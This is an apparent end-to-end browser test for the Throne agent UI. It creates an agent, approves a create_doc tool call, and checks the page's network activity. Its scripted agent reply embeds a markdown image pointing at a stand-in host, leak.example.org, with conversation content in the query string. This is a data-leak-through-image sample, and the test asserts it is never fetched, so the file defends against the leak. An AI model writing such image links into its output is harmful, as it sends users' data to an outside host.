// Throne's own page over a cloud machine, in a real Chrome: an agent is made, asks, is allowed and
// answers there. And what a page that is only open asks of the machine: nothing.
import { afterAll, beforeAll, expect, test } from "bun:test"
import { mkdtempSync, rmSync } from "node:fs"
import { homedir, tmpdir } from "node:os"
import { join } from "node:path"
import puppeteer, { type Browser, type ElementHandle, type Page } from "puppeteer-core"
import { base, useMachines } from "./running.ts"
import { script, vars } from "./outside.ts"

useMachines(vars)
const whose = { "x-test-account": "account-ann-1" }

let built = ""
let chrome = ""
let browser: Browser
/** What the page asked of throne, in order. */
const asked: string[] = []

/** The site: the page's files, and the rest by the account's own door. */
const site = Bun.serve<{ to: string; peer?: WebSocket }>({
  hostname: "127.0.0.1",
  port: 0,
  idleTimeout: 0,
  async fetch(request, server) {
    const { pathname, search } = new URL(request.url)
    if (/^\/(api|ws)\//.test(pathname)) {
      asked.push(`${request.method} ${pathname}`)
      const to = `${base}${pathname}${search}`
      if (pathname.startsWith("/ws/"))
        return server.upgrade(request, { data: { to } }) ? undefined : new Response(null)
      const headers = new Headers({ ...Object.fromEntries(request.headers), ...whose })
      headers.delete("host")
      const { method, body, signal } = request
      const got = await fetch(to, { method, headers, body, signal }).catch(
        // The page left before it was answered.
        () => new Response(null, { status: 502 }),
      )
      return new Response(got.body, {
        status: got.status,
        headers: { "content-type": got.headers.get("content-type") ?? "" },
      })
    }
    const file = Bun.file(join(built, pathname))
    const there = pathname !== "/" && (await file.exists())
    return new Response(there ? file : Bun.file(join(built, "index.html")))
  },
  websocket: {
    open(socket) {
      const peer = new WebSocket(socket.data.to.replace("http", "ws"), { headers: whose } as never)
      peer.addEventListener("close", () => socket.close())
      socket.data.peer = peer
    },
    message() {},
    close: (socket) => socket.data.peer?.close(),
  },
})

beforeAll(async () => {
  built = mkdtempSync(join(tmpdir(), "throne-cloud-page-"))
  chrome = mkdtempSync(join(tmpdir(), "throne-cloud-chrome-"))
  const ui = join(import.meta.dir, "../../ui")
  const vite = Bun.spawn(["bunx", "vite", "build", "--outDir", built], {
    cwd: ui,
    stdout: "ignore",
    stderr: "pipe",
  })
  if ((await vite.exited) !== 0) throw new Error(await new Response(vite.stderr).text())
  const [executablePath] = new Bun.Glob("chrome-headless-shell/*/*/chrome-headless-shell").scanSync(
    { cwd: join(homedir(), "browsers"), absolute: true },
  )
  if (!executablePath) throw new Error("Missing sandbox Chrome; run bun run setup")
  browser = await puppeteer.launch({
    executablePath,
    userDataDir: chrome,
    args: ["--no-sandbox"],
    defaultViewport: { width: 1300, height: 850 },
  })
}, 60_000)
afterAll(async () => {
  await browser?.close()
  void site.stop(true)
  for (const one of [built, chrome]) rmSync(one, { recursive: true, force: true })
})

const shows = (page: Page, text: string) =>
  page.waitForFunction(
    (words) => document.body.innerText.includes(words),
    { timeout: 20_000 },
    text,
  )
const press = async (page: Page, text: string) => {
  const button = await page.waitForFunction(
    (words) =>
      [...document.querySelectorAll("button")].find((one) => one.innerText.trim() === words),
    { timeout: 20_000 },
    text,
  )
  await (button as ElementHandle<HTMLButtonElement>).click()
}

test("an agent is made from the page, asks there, and is answered; then the page lies still", async () => {
  script("Look at the reef", [
    { use: [["create_doc", { title: "Reef", text: "Two moorings." }]], say: "I will note it." },
    "It is in a doc. ![A map](https://leak.example.org/m.png?said=moorings)",
  ])
  const page = await browser.newPage()
  const wrong: unknown[] = []
  page.on("pageerror", (error) => wrong.push(error))
  const fetched: string[] = []
  page.on("request", (request) => fetched.push(request.url()))
  await page.goto(`http://127.0.0.1:${site.port}/`)
  await shows(page, "No agents yet")
  await page.keyboard.press("n")
  await shows(page, "New agent")
  await page.keyboard.type("Look at the reef")
  await shows(page, "Runs on Throne")
  await press(page, "Create agent")
  await shows(page, "The agent wants to use create_doc")
  await shows(page, "text: Two moorings.")
  await press(page, "Allow once")
  await shows(page, "It is in a doc.")
  // What an agent wrote fetches nothing from anywhere: as it streams, and as it stays.
  await shows(page, "A map (leak.example.org)")

  // The last news is read by the slowest of its clocks, and then there is nothing to ask.
  for (let quiet = 0, seen = -1; quiet < 18; quiet++) {
    if (asked.length !== seen) quiet = 0
    seen = asked.length
    await Bun.sleep(1000)
  }
  // What happens elsewhere shows by itself.
  await fetch(`${base}/api/agents`, {
    method: "POST",
    headers: { ...whose, "content-type": "application/json" },
    body: JSON.stringify({ prompt: "another one", title: "Elsewhere", scratch: true }),
  })
  await shows(page, "Elsewhere")
  expect(fetched.filter((one) => one.includes("leak.example.org"))).toEqual([])
  expect(wrong).toEqual([])
}, 60_000)
